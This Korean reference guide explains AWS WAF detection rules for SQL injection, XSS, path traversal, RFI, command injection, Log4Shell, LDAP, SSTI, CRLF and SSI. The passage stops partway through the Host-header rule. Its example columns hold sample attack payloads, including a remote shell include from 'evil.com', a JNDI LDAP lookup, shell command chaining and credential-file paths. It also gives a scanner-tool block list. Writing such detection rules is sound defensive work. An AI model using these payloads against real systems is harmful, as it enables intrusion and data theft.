# G-17a AWS WAF 웹 공격 탐지 규칙 해설서 (`R-006 ~ R-024`, `R-010` 제외)

이 문서는 `data/postgres-init/rules/g17a/`에 등록된 **18개 AWS WAF 단일 이벤트 탐지 규칙** 각각에 대해 아래 네 가지를 정리한 참고 문서다.

1. **어떤 공격을 탐지해야 하는지**
2. **탐지 규칙의 연산자 표기**
3. **정규식(조건) 조각별 한국어 해석 · 막는 공격 행위 · 예시**
4. **왜 그 필드와 연산자로 그렇게 탐지하는지**

---

## 공통 전제 · 연산자 · 정규식 기호 사전

- **공통 전제**: 모든 18개 규칙은 `source_type = 'aws_waf'`, `engine = 'simple'`, `group_by = 'src_ip'`, `on_missing = 'skip'`으로 동작한다.
- **AWS WAF 관리형 라벨(`rule_labels`) 미사용 / `action = 'allow'` 제한 미적용**: WAF 라벨에 의존하지 않고 정규화된 요청 필드를 직접 검사한다.
- **`http_headers` 정규화 형식**: `소문자이름: 값\n소문자이름: 값` 형태의 줄바꿈 문자열(`G-13_CollectWaf.md`).
- **연산자 표기**:
  - `=` : 값 전체가 정확히 일치 (`equal`)
  - `IN` / `NOT IN` : 값 전체가 목록에 포함 / 미포함 (`in` / `not_in`)
  - `REGEX` : 문자열 안에 정규식 패턴이 부분 포함 (`regex`, `find()`)
  - `NOT REGEX` : 문자열 안에 정규식 패턴이 없음 (`not_regex`, 값이 존재할 때만 반전하며 `null`이면 `skip`)
  - `AND` (`all`) : 모든 조건을 동시에 만족해야 탐지
  - `OR` (`any`) : 여러 조건 중 하나라도 만족하면 탐지

### 정규식 기호 미니 사전
| 기호 | 뜻 |
|---|---|
| `(?i)` | 대소문자 무시 (`UNION` = `union`) |
| `(?m)` / `(?im)` | 멀티라인 모드 (`^`와 `$`가 전체 문자열이 아니라 **각 줄의 시작·끝**에 매칭) |
| `\|` | `OR` (왼쪽 또는 오른쪽 패턴 중 하나라도 맞으면 일치) |
| `\s` / `\S` | 공백 문자 1개 / 공백이 아닌 문자 1개 |
| `\d` / `\w` | 숫자(`0-9`) 1개 / 영문·숫자·`_` 1개 |
| `.` | 아무 문자나 1개 (`.+`는 1글자 이상, `.*`는 0글자 이상) |
| `*` / `+` / `?` | 앞 항목이 **0개 이상** / **1개 이상** / **있어도 되고 없어도 됨(선택)** |
| `{0,40}` | 앞 항목이 **0회~40회** 반복 |
| `^` / `$` | 줄(또는 문자열)의 **시작** / **끝** |
| `\b` | 단어 경계 (예: `id\b`는 `id`는 잡지만 `idea`는 안 잡음) |
| `\(`, `\.`, `\$`, `\\` | 특수문자 `(`, `.`, `$`, `\` 그 자체를 문자 그대로 찾음 |
| `[abc]` / `[^abc]` | `a`·`b`·`c` 중 1글자 / `a`·`b`·`c`를 **제외한** 1글자 |

*(참고: 아래 패턴 표기에서는 읽기 편하도록 `|` 양옆에 공백을 넣었지만, 실제 `.sql` 파일에는 공백 없이 붙어 있다.)*

---

## 규칙별 상세 해설 (18개)

### R-006 · SQL Injection (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-006_sqli.sql`
- **1. 탐지해야 하는 공격**: 웹 요청에 SQL 구문을 끼워 넣어 DB 조회 조건을 조작하거나 데이터를 탈취하는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path     REGEX SQLi패턴)
  OR (url_query    REGEX SQLi패턴)
  OR (http_headers REGEX SQLi패턴)
  ```
- **3. `SQLi패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `union(\s\|%20\|%2b\|\+)+(all(\s\|%20\|%2b\|\+)+)?select` | `UNION SELECT` 또는 `UNION ALL SELECT` (사이 공백·`+`·`%20` 허용) | 기존 쿼리 결과에 공격자가 지정한 다른 테이블(계정·비밀번호 등) 결과를 덧붙여 한 번에 탈취하는 **Union-based SQLi** | `UNION SELECT`, `union+all+select` |
  | 2 | `select(\s\|%20)+.+(\s\|%20)+from` | `SELECT (컬럼) FROM` 조회 구문 | 서브쿼리나 추가 조회문을 삽입해 임의 테이블 데이터를 직접 조회·추출하는 **In-band / Error-based SQLi** | `SELECT * FROM users` |
  | 3 | `sleep\s*\(` | `SLEEP(` 함수 | 조건 참/거짓에 따라 응답을 의도적으로 지연시켜 한 글자씩 데이터를 추론하는 **MySQL Time-based Blind SQLi** | `SLEEP(5)`, `sleep (15)` |
  | 4 | `benchmark\s*\(` | `BENCHMARK(` 함수 | 연산을 대량 반복시켜 CPU 부하와 응답 지연으로 참/거짓을 판별하는 **MySQL Time-based Blind SQLi** | `BENCHMARK(100000,MD5(1))` |
  | 5 | `waitfor(\s\|%20)+delay` | `WAITFOR DELAY` 구문 | 지정 시간 동안 DB 응답을 멈춰 조건 참/거짓을 확인하는 **MSSQL Time-based Blind SQLi** | `WAITFOR DELAY '0:0:5'` |
  | 6 | `('\|%27)(\s\|%20)*(or\|and)(\s\|%20)*['"0-9]+\s*=\s*['"0-9]+` | 작은따옴표(`'`/`%27`) 뒤 `OR`/`AND` + `1=1` 같은 비교식 | 로그인·조회 `WHERE` 조건을 항상 참(`1=1`)으로 조작해 인증을 우회하거나 전체 데이터를 노출하는 **인증 우회 · Boolean SQLi** | `' OR 1=1`, `%27or%201=1` |
  | 7 | `information_schema` | DB 메타데이터 스키마 이름 | DB 내부 테이블명·컬럼명 구조를 먼저 캐내어 후속 탈취 쿼리를 만드는 **DB 스키마 정찰(Enumeration) SQLi** | `FROM information_schema.tables` |
- **4. 왜 이렇게 탐지하는가**:
  - 공격이 경로·쿼리·헤더 중 어디든 들어올 수 있어 3개 필드를 `OR`로 묶는다.
  - `select`·`or` 같은 단일 단어는 일반 검색어 오탐이 크므로 `UNION SELECT`, `' OR 1=1`처럼 SQL 문법 조합을 `REGEX`로 매칭한다.

---

### R-007 · XSS (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-007_xss.sql`
- **1. 탐지해야 하는 공격**: 악성 JavaScript를 요청에 삽입해 피해자 브라우저에서 실행시켜 쿠키 탈취·세션 하이재킹을 노리는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path     REGEX XSS패턴)
  OR (url_query    REGEX XSS패턴)
  OR (http_headers REGEX XSS패턴)
  ```
- **3. `XSS패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `<\s*script` / `%3c\s*script` | `<script` 시작 태그 (공백·URL 인코딩 `%3c` 포함) | 페이지에 새 `<script>` 태그를 삽입해 악성 JS를 직접 실행시키는 **기본 태그 주입 XSS (인코딩 우회 포함)** | `<script>`, `%3cscript` |
  | 2 | `</\s*script\s*>` | `</script>` 닫는 태그 | 기존 `<script>` 블록을 강제로 닫아 문맥을 탈출한 뒤 새 악성 태그·코드를 끼워 넣는 **컨텍스트 탈출 XSS** | `</script>` |
  | 3 | `javascript\s*:` | `javascript:` 스킴 | 링크(`href`)·리소스(`src`) 속성에 JS 실행 스킴을 넣어 클릭·로드 시 스크립트를 실행하는 **URL 스킴 기반 XSS** | `javascript:alert(1)` |
  | 4 | `on(error\|load\|mouseover\|focus\|click)\s*=` | HTML 이벤트 핸들러 속성 | `<script>` 태그 차단을 우회해 `<img>`·`<svg>` 등의 이벤트 속성으로 JS를 자동 실행하는 **이벤트 핸들러 기반 XSS** | `onerror=alert(1)`, `onload=...` |
  | 5 | `alert(\?\.)?\s*(\(\|%28)` | `alert(` 호출 (옵셔널 체이닝 `?.` 및 `%28` 인코딩 포함) | XSS 취약점 존재 여부를 검증(PoC)하거나 `?.` 문법으로 필터를 우회해 JS 함수를 호출하는 **XSS PoC · 우회 실행** | `alert(1)`, `alert?.(1)` |
  | 6 | `document(\?\.)?\.cookie` | 브라우저 쿠키 접근 구문 (`?.` 우회 포함) | 피해자 브라우저의 인증 세션 쿠키를 읽어 공격자 서버로 빼돌리는 **쿠키 탈취 · 세션 하이재킹 XSS** | `document.cookie`, `document?.cookie` |
- **4. 왜 이렇게 탐지하는가**:
  - XSS 페이로드는 URI·쿼리·`Referer` 등 헤더로 모두 들어올 수 있어 3개 필드를 `OR`로 검사한다.
  - 인코딩(`%3c`, `%28`)과 GoTestWAF 변형(`alert?.(document?.cookie)`)을 한 번에 잡기 위해 `REGEX`를 사용한다.

---

### R-008 · Path Traversal · LFI (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-008_path_traversal_lfi.sql`
- **1. 탐지해야 하는 공격**: 상위 디렉토리 이동(`../`)으로 웹 루트 밖의 시스템 민감 파일을 열람하려는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path  REGEX LFI패턴)
  OR (url_query REGEX LFI패턴)
  ```
- **3. `LFI패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `(\.\.\|%2e%2e)(/\|\\\|%2f\|%5c)` | `..` 또는 `%2e%2e` 뒤에 슬래시(`/`, `\`, `%2f`, `%5c`)가 오는 상위 폴더 이동 | 웹 루트 디렉토리 밖으로 벗어나 서버의 임의 파일을 읽으려는 **디렉토리 탐색(Path Traversal · 인코딩 우회 포함)** | `../../etc/passwd`, `%2e%2e%2f` |
  | 2 | `/etc/(passwd\|shadow)` | 리눅스 계정·비밀번호 해시 파일 경로 | 서버의 시스템 계정 목록이나 암호 해시 파일을 탈취하려는 **리눅스 계정 정보 유출 LFI** | `/etc/passwd`, `/etc/shadow` |
  | 3 | `boot\.ini` / `win\.ini` | 윈도우 시스템 설정 파일명 | 윈도우 서버 환경 여부와 경로 구조를 확인하기 위해 대표 시스템 파일을 여는 **윈도우 파일 열람 LFI** | `c:\windows\win.ini` |
  | 4 | `/proc/self/` | 현재 프로세스 가상 파일 시스템 경로 | 실행 중인 웹 프로세스의 환경변수(API 키·DB 비밀번호)·명령줄·메모리를 빼내는 **프로세스 비밀정보 탈취 LFI** | `/proc/self/environ` |
- **4. 왜 이렇게 탐지하는가**:
  - 경로 이동은 URL 경로 자체나 파일 파라미터(`?file=`)로 들어오므로 `url_path`·`url_query`를 `OR`로 본다.
  - 슬래시 종류(`/`, `\`)와 URL 인코딩 변형(`%2e%2e%2f`)을 함께 잡기 위해 `REGEX`를 쓴다.

---

### R-009 · RFI (`P1`)
- **파일**: `data/postgres-init/rules/g17a/R-009_rfi.sql`
- **1. 탐지해야 하는 공격**: 서버가 외부 공격자 URL의 원격 스크립트나 PHP 스트림을 코드로 불러와 실행(RCE)하게 만드는 공격.
- **2. 연산자 표기**:
  ```text
  url_query REGEX RFI패턴
  ```
- **3. `RFI패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `(^\|&)(file\|page\|include\|path\|load\|template\|src\|doc)=(https?\|ftp\|php\|data)(:\|%3a)(//\|%2f%2f)` | 쿼리 시작(`^`)이나 `&` 뒤의 파일/템플릿 파라미터 값으로 외부 URL 스킴 전달 | 공격자 외부 서버에 올려둔 웹쉘·악성 스크립트를 서버가 원격으로 불러와 실행하게 만드는 **원격 파일 포함(RFI) → 원격 코드 실행(RCE)** | `template=http://evil.com/shell.txt` |
  | 2 | `php://(input\|filter)` | PHP 스트림 래퍼(`input`·`filter`) | HTTP 요청 본문을 PHP 코드로 직접 실행(`php://input`)하거나, 서버 소스코드(설정·DB 키)를 Base64로 인코딩해 유출(`php://filter`)하는 **PHP 래퍼 악용 공격** | `file=php://filter/convert.base64-encode/...` |
  | 3 | `data://text/` | Data URI 스킴 | 외부 서버 연결이 막혀 있을 때 URL 자체에 악성 스크립트를 인라인으로 넣어 서버에서 실행시키는 **Data URI 기반 코드 실행(RCE)** | `page=data://text/plain;base64,...` |
- **4. 왜 이렇게 탐지하는가**:
  - 단순 `http://`만 잡으면 정상 리다이렉트·콜백 파라미터와 겹쳐 오탐이 크므로, **파일 포함 성격의 키 + 외부 스킴 조합**만 `url_query`에서 정밀 매칭한다.

---

### R-011 · OS Command Injection (`P1`)
- **파일**: `data/postgres-init/rules/g17a/R-011_os_cmd_injection.sql`
- **1. 탐지해야 하는 공격**: 서버의 시스템 쉘 호출에 명령 구분자를 끼워 넣어 임의 OS 명령을 실행하려는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path     REGEX CMD패턴)
  OR (url_query    REGEX CMD패턴)
  OR (http_headers REGEX CMD패턴)
  ```
- **3. `CMD패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `(;\|\|\|&&\|`\|%3b\|%7c\|%60)(\s\|%20)*(cat\|id\|whoami\|uname\|wget\|curl\|sh\|bash\|nc\|python\|perl)\b` | 쉘 구분자(`;`, `\|`, `&&`, `` ` `` 및 인코딩) 뒤 OS 명령어(단어 경계 `\b`) | 기존 명령 뒤에 쉘 연결자로 새 명령을 이어 붙여 계정 확인(`id`·`whoami`), 파일 열람(`cat`), 악성코드 다운로드(`curl`·`wget`), 리버스 쉘(`nc`·`bash`·`python`)을 실행하는 **명령 체이닝 OS Command Injection** | `;cat /etc/hosts`, `\|id`, `%60curl` |
  | 2 | `\$\([^)]+\)` | 쉘 명령 치환 문법 `$(명령어)` | 인자 문자열 안에서 하위 쉘 명령을 먼저 실행시켜 결과를 출력하거나 서버를 제어하는 **서브쉘 치환(Command Substitution) 공격** | `$(whoami)`, `$(id)` |
  | 3 | `--exec=(`\|%60)?` | CLI 도구의 `--exec=` 옵션 | 서버가 `git` 등 외부 CLI를 호출할 때 실행 옵션 자체를 끼워 넣어 임의 명령을 실행시키는 **인자 주입(Argument Injection → RCE)** | `--exec=\`id\``, `--exec=%60id%60` |
- **4. 왜 이렇게 탐지하는가**:
  - `id`·`cat`만 찾으면 `product_id`, `category` 같은 정상 단어에 오탐이 터지므로, **쉘 구분자 바로 뒤에 독립 단어(`\b`)로 명령어가 올 때만** `REGEX`로 탐지한다.

---

### R-012 · Log4j RCE (`P1`)
- **파일**: `data/postgres-init/rules/g17a/R-012_log4j_rce.sql`
- **1. 탐지해야 하는 공격**: Log4j JNDI Lookup 구문(`${jndi:ldap://...}`)을 주입해 원격 코드를 실행시키는 공격(Log4Shell).
- **2. 연산자 표기**:
  ```text
  (url_path     REGEX Log4j패턴)
  OR (url_query    REGEX Log4j패턴)
  OR (http_headers REGEX Log4j패턴)
  ```
- **3. `Log4j패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `\$\{(jndi\|lower\|upper\|env\|sys\|ctx)\s*:` | `${` 뒤에 Log4j Lookup 키워드 + `:` | 서버가 로그를 기록할 때 공격자 LDAP/RMI 서버에서 악성 클래스를 받아 실행(`jndi:`)하거나, 환경변수·시스템 속성을 유출(`env:`·`sys:`)하고, 대소문자 변환(`lower:`·`upper:`)으로 `${jndi:` 문자열을 숨겨 탐지를 피하는 **Log4Shell RCE · 비밀정보 유출 · 난독화 우회** | `${jndi:ldap://evil/a}`, `${lower:j}ndi` |
  | 2 | `%24%7b(jndi\|lower\|upper\|env\|sys\|ctx)%3a` | `${...:`의 URL 인코딩 변형 (`$`=`%24`, `{`=`%7b`, `:`=`%3a`) | URL 인코딩으로 평문 `${jndi:` 탐지를 회피해 서버 디코딩 후 Log4j에 전달하려는 **인코딩 우회 Log4Shell 공격** | `%24%7bjndi%3aldap://...` |
- **4. 왜 이렇게 탐지하는가**:
  - Log4j 공격은 서버가 로깅하는 모든 위치(`X-Api-Version`, `User-Agent` 헤더, URI, 쿼리)로 들어오므로 3개 필드를 `OR`로 검사하며, `${lower:}` 같은 난독화 우회까지 `REGEX`로 포착한다.

---

### R-013 · LDAP Injection (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-013_ldap_injection.sql`
- **1. 탐지해야 하는 공격**: LDAP 검색 필터에 논리 연산 구문을 끼워 넣어 인증을 우회하거나 전체 계정을 조회하는 공격.
- **2. 연산자 표기**:
  ```text
  (url_query    REGEX LDAP패턴)
  OR (http_headers REGEX LDAP패턴)
  ```
- **3. `LDAP패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `\)\s*\([\|&!]\s*\(` | 기존 필터 닫기 `)` 후 논리식 `(\|(` · `(&(` · `(!(` 열기 | 원래 로그인·검색 필터를 강제로 닫고 `OR`/`AND`/`NOT` 조건을 새로 열어 인증을 우회하거나 전체 디렉토리 정보를 추출하는 **LDAP 필터 논리 조작 공격** | `admin)(\|(uid=*))` |
  | 2 | `\(\*\)\s*\(` | 와일드카드 필터 `(*)(` 결합 | 모든 값에 매칭되는 와일드카드 조건을 결합해 비밀번호 검증을 무력화하거나 모든 계정을 조회하는 **와일드카드 LDAP 인증 우회** | `(*)(uid=*)` |
  | 3 | `%29\s*%28(%7c\|%26\|%21)%28` | `)(\|(` · `(&(` · `(!(`의 URL 인코딩 변형 | 괄호와 연산자를 URL 인코딩해 평문 필터링을 회피하려는 **인코딩 우회 LDAP Injection** | `%29%28%7c%28` |
  | 4 | `\)\(\w+=\*\)` | `)` 뒤 `(속성명=*)` 조건 추가 | 특정 속성(`uid`, `mail`, `userPassword` 등)의 존재 여부를 판별해 계정·속성 값을 하나씩 추론하는 **Blind LDAP 속성 열거 공격** | `)(uid=*)` |
- **4. 왜 이렇게 탐지하는가**:
  - 일반 괄호 하나만 보면 정상 텍스트와 구분되지 않으므로, LDAP 필터 특유의 연속 괄호+연산자 구조를 `REGEX`로 잡는다.

---

### R-014 · SSTI (`P1`)
- **파일**: `data/postgres-init/rules/g17a/R-014_ssti.sql`
- **1. 탐지해야 하는 공격**: 서버 템플릿 엔진(Jinja2·Twig·Freemarker·EL) 표현식을 주입해 서버 코드를 실행하려는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path     REGEX SSTI패턴)
  OR (url_query    REGEX SSTI패턴)
  OR (http_headers REGEX SSTI패턴)
  ```
- **3. `SSTI패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `\{\{[^}]{0,120}(__class__\|__mro__\|__subclasses__\|config\|self\|\d+\s*\*\s*\d+)[^}]{0,120}\}\}` | `{{ ... }}` 안에 파이썬 내부 속성 또는 곱셈 테스트 포함 (`{0,120}` 길이 제한) | `{{7*7}}`로 템플릿 실행 취약점을 탐지(PoC)하거나, `config`로 서버 비밀키를 탈취하고, `__class__`/`__mro__`/`__subclasses__` 체인을 타고 올라가 OS 명령 실행 함수까지 도달하는 **Jinja2/Twig/Python SSTI → RCE** | `{{7*7}}`, `{{''.__class__.__mro__}}` |
  | 2 | `\$\{\s*\d+\s*\*\s*\d+\s*\}` | EL 템플릿 수식 테스트 `${숫자*숫자}` | Java JSP/Spring EL·Velocity 등에서 서버 측 표현식이 평가되는지 확인하는 **Java EL SSTI 취약점 정찰(PoC)** | `${7*7}` |
  | 3 | `<#assign\b` | Freemarker 템플릿 변수 할당 지시문 | Freemarker 엔진에서 `Execute` 같은 위험 유틸리티 객체를 변수에 바인딩해 서버 OS 명령을 실행하는 **Freemarker SSTI → RCE** | `<#assign ex="freemarker.template.utility.Execute"?new()>` |
- **4. 왜 이렇게 탐지하는가**:
  - 단순 `{{`만 찾으면 일반 데이터와 오탐이 나므로, 중괄호 안에 실제 템플릿 실행 키워드나 수식이 들어있는 경우만 `REGEX`로 매칭하고 길이 상한(`{0,120}`)으로 ReDoS를 방지한다.

---

### R-015 · CRLF Injection (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-015_crlf_injection.sql`
- **1. 탐지해야 하는 공격**: 개행 문자 인코딩을 주입해 HTTP 응답 헤더(`Set-Cookie`, `Location`)를 위조하거나 응답 분할을 일으키는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path  REGEX CRLF패턴)
  OR (url_query REGEX CRLF패턴)
  ```
- **3. `CRLF패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `(%0d%0a\|%0d\|%0a\|%e5%98%8d\|%e5%98%8a)` | ASCII 개행 인코딩(`%0d%0a`, `%0d`, `%0a`) 또는 유니코드 개행 우회(`%e5%98%8d`, `%e5%98%8a`) | HTTP 헤더 줄바꿈을 강제로 만들어 새 헤더나 두 번째 HTTP 응답을 끼워 넣으려는 **개행 주입 · 유니코드 정규화 우회** | `%0d%0a`, `%e5%98%8d` |
  | 2 | `.{0,40}(set-cookie\|location\|content-length\|http/\|x-forwarded-)` | 개행 인코딩 뒤 40자 이내에 위조할 HTTP 헤더/응답 키워드가 뒤따름 | 공격자 세션을 강제 주입(`Set-Cookie` 세션 고정), 피싱 페이지 이동(`Location`), 두 번째 응답 조작(`HTTP/`·`Content-Length` 응답 분할 · 캐시 포이즈닝)하는 **HTTP 헤더 주입 · 응답 분할(Response Splitting)** | `%e5%98%8dSet-cookie%3acrlf%3dinjection` |
- **4. 왜 이렇게 탐지하는가**:
  - 단순 줄바꿈(`%0a`)만 잡으면 정상 멀티라인 텍스트에 오탐이 생기므로, 개행 직후 HTTP 응답 헤더 이름이 결합된 패턴만 `REGEX`로 잡는다.

---

### R-016 · SSI Injection (`P1`)
- **파일**: `data/postgres-init/rules/g17a/R-016_ssi_injection.sql`
- **1. 탐지해야 하는 공격**: HTML 주석 모양의 서버 지시문(`<!--#exec ...-->`)을 삽입해 서버 명령이나 파일을 실행시키는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path  REGEX SSI패턴)
  OR (url_query REGEX SSI패턴)
  ```
- **3. `SSI패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `(<!--\|%3c!--)\s*#(exec\|include\|echo\|config\|flastmod\|fsize)\b` | HTML 주석 시작(`<!--` 또는 `%3c!--`) 뒤 `#` + SSI 지시어(단어 경계 `\b`) | 웹 서버가 페이지를 렌더링할 때 임의 OS 명령을 실행(`#exec`), 서버 로컬 파일 내용을 페이지에 삽입해 유출(`#include`), 서버 환경변수·파일 정보를 노출(`#echo`·`#fsize`·`#flastmod`)하는 **SSI 기반 원격 명령 실행(RCE) · 파일 유출** | `<!--#exec cmd="whoami"-->`, `%3c!--#include virtual="..."` |
- **4. 왜 이렇게 탐지하는가**:
  - 일반 HTML 주석(`<!-- note -->`)은 통과시키고 `#exec`/`#include` 같은 서버 지시어가 결합된 구문만 정확히 잡기 위해 `REGEX`를 사용한다.

---

### R-017 · 민감 경로 접근 (`P3`)
- **파일**: `data/postgres-init/rules/g17a/R-017_sensitive_path.sql`
- **1. 탐지해야 하는 공격**: 환경변수(`.env`), Git 저장소(`.git`), 백업 파일(`.bak`, `.sql`), 관리자 경로 등을 탐색해 기밀 정보를 캐내려는 정찰 행위.
- **2. 연산자 표기**:
  ```text
  url_path REGEX 민감경로패턴
  ```
- **3. `민감경로패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `/\.env\b` | `/.env` 환경 설정 파일 접근 (`\b`로 단어 끝 구분) | DB 비밀번호·API 키·JWT 시크릿 등이 담긴 환경변수 파일을 직접 다운로드하려는 **자격증명 파일 탈취 정찰** | `/.env`, `/.env.local` |
  | 2 | `/\.git(/\|$)` / `/\.aws(/\|$)` / `/\.htaccess` | 숨김 설정·자격증명 폴더 및 파일 (`/` 또는 경로 끝 `$`) | 노출된 `.git` 저장소에서 전체 소스코드·커밋 이력을 복원하거나, `.aws` 클라우드 키·웹 접근제어 설정(`.htaccess`)을 빼내는 **소스코드 · 클라우드 자격증명 노출 탐색** | `/.git/config`, `/.aws/credentials`, `/.htaccess` |
  | 3 | `/(wp-admin\|phpmyadmin\|actuator\|server-status\|backup)(/\|$)` | 관리자·모니터링·백업 경로 (뒤에 `/` 또는 끝 `$`만 매칭) | 관리 콘솔 탈취(`wp-admin`·`phpmyadmin`), Spring Actuator 메모리·환경변수 노출(`/actuator/env`), 서버 상태·백업 폴더 노출을 노리는 **관리·디버그 엔드포인트 강제 탐색(Forced Browsing)** | `/actuator/env`, `/backup/` (`/backup-guide`는 미탐지) |
  | 4 | `\.(bak\|sql\|swp)$` | 경로가 `.bak`, `.sql`, `.swp` 확장자로 끝남(`$`) | 실수로 웹 루트에 남겨둔 DB 덤프(`.sql`)·소스 백업(`.bak`)·에디터 임시파일(`.swp`)을 받아가는 **백업·잔여 파일 탈취 공격** | `/db_dump.sql`, `/config.bak` |
- **4. 왜 이렇게 탐지하는가**:
  - 경로 대상 정찰이므로 `url_path`만 보며, `(/|$)`와 `$` 경계를 붙여 유사 정상 경로의 오탐을 줄인다.

---

### R-018 · 비허용 HTTP Method (`P3`)
- **파일**: `data/postgres-init/rules/g17a/R-018_disallowed_method.sql`
- **1. 탐지해야 하는 공격**: 웹 앱에서 쓰지 않는 위험·비표준 메서드(`TRACE`, `CONNECT`, `PROPFIND` 등)로 서버 정보를 수집하거나 프록시를 악용하는 시도.
- **2. 연산자 표기**:
  ```text
  http_method NOT IN ('GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'HEAD')
  ```
- **3. 조건 해석**:
  | # | 조건 | 한국어 해석 | 막는 공격 (공격 행위) | 결과 예시 |
  |---|---|---|---|---|
  | 1 | `NOT IN ('GET','POST','PUT','DELETE','PATCH','OPTIONS','HEAD')` | `http_method` 값이 허용된 7개 표준 메서드 중 **어느 것과도 같지 않으면** 탐지 | `TRACE`(Cross-Site Tracing으로 `HttpOnly` 쿠키·인증 헤더 탈취), `CONNECT`(오픈 프록시 악용), `PROPFIND`/`MKCOL`(WebDAV 파일 열거·업로드), 비표준 메서드로 접근 통제를 우회하는 **HTTP Method 악용 · Verb Tampering 공격** | `TRACE` → 탐지 / `GET` → 통과 |
- **4. 왜 이렇게 탐지하는가**:
  - 정상 메서드는 7개로 고정되어 있고 비정상 메서드는 공격자가 임의로 만들 수 있으므로, `REGEX`보다 빠르고 명확한 화이트리스트 반전(`NOT IN`)을 쓴다.

---

### R-019 · 악성 스캐너 접근 의심 (`P3`)
- **파일**: `data/postgres-init/rules/g17a/R-019_scanner_ua.sql`
- **1. 탐지해야 하는 공격**: 자동화 취약점 스캐너·공격 도구가 기본 `User-Agent`로 정찰·공격하는 행위.
- **2. 연산자 표기**:
  ```text
  (user_agent   REGEX 스캐너패턴)
  OR (http_headers REGEX '(?im)^user-agent:\s*.*스캐너패턴')
  ```
- **3. `스캐너패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `(sqlmap\|nikto\|nmap\|masscan\|nuclei\|gobuster\|dirbuster\|wfuzz\|ffuf\|acunetix\|nessus\|burpcollaborator\|gotestwaf)` | 알려진 취약점 스캐너·공격 도구 시그니처 포함 | 자동 SQLi 공격(`sqlmap`), 숨겨진 경로·파일 무차별 대입(`gobuster`·`dirbuster`·`wfuzz`·`ffuf`), CVE·취약점 자동 스캔(`nuclei`·`nikto`·`nessus`·`acunetix`), 포트 스캔(`nmap`·`masscan`), OOB 콜백(`burpcollaborator`) 등 **자동화 정찰 · 취약점 스캐닝 공격** | `sqlmap/1.8.2#stable`, `GoTestWAF/0.5` |
  | 2 | `(?im)^user-agent:\s*.*(위 목록)` | `http_headers`의 `user-agent:` 줄(`^`) 안에 위 도구 시그니처 포함 | 전용 `user_agent` 필드가 비어 있거나 정규화 누락 시에도 헤더 원문에서 위 **자동화 정찰 · 취약점 스캐닝 도구**를 놓치지 않고 포착 | `user-agent: nikto/2.1.6` |
- **4. 왜 이렇게 탐지하는가**:
  - 도구 이름 뒤에 버전 번호가 붙어 들어오므로 부분 매칭(`REGEX`)이 필요하며, `user_agent`가 비고 `http_headers`에만 남아있는 경우까지 잡기 위해 두 필드를 `OR`로 본다.

---

### R-020 · 비정상 Host 접근 (`P3`)
- **파일**: `data/postgres-init/rules/g17a/R-020_abnormal_host.sql`
- **1. 탐지해야 하는 공격**: `Host` 헤더를 외부 임의 도메인으로 변조하는 Host Header Injection 공격.
- **2. 연산자 표기**:
  ```text
  (http_headers REGEX     '(?im)^host:\s*\S')
  AND (http_headers NOT REGEX '(?im)^host:\s*(juice-shop|localhost|127\.0\.0\.1|[a-z0-9-]+\.ap-northeast-2\.elb\.amazonaws\.com)(:\d+)?$')
  ```
- **3. 조건 조각별 해석** (`(?im)` 대소문자 무시 + 줄 단위 `^`/`$`):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 / 통과 예시 |
  |---|---|---|---|---|
  | 1 | `REGEX '(?im)^host:\s*\S'` | `http_headers`에 `host:` 값이 **존재**함 | *(사전 조건)* `Host` 헤더가 아예 없는 로그의 오탐을 방지 | `host: evil.example` → 존재(계속 검사) / `host` 없음 → 미탐지 |
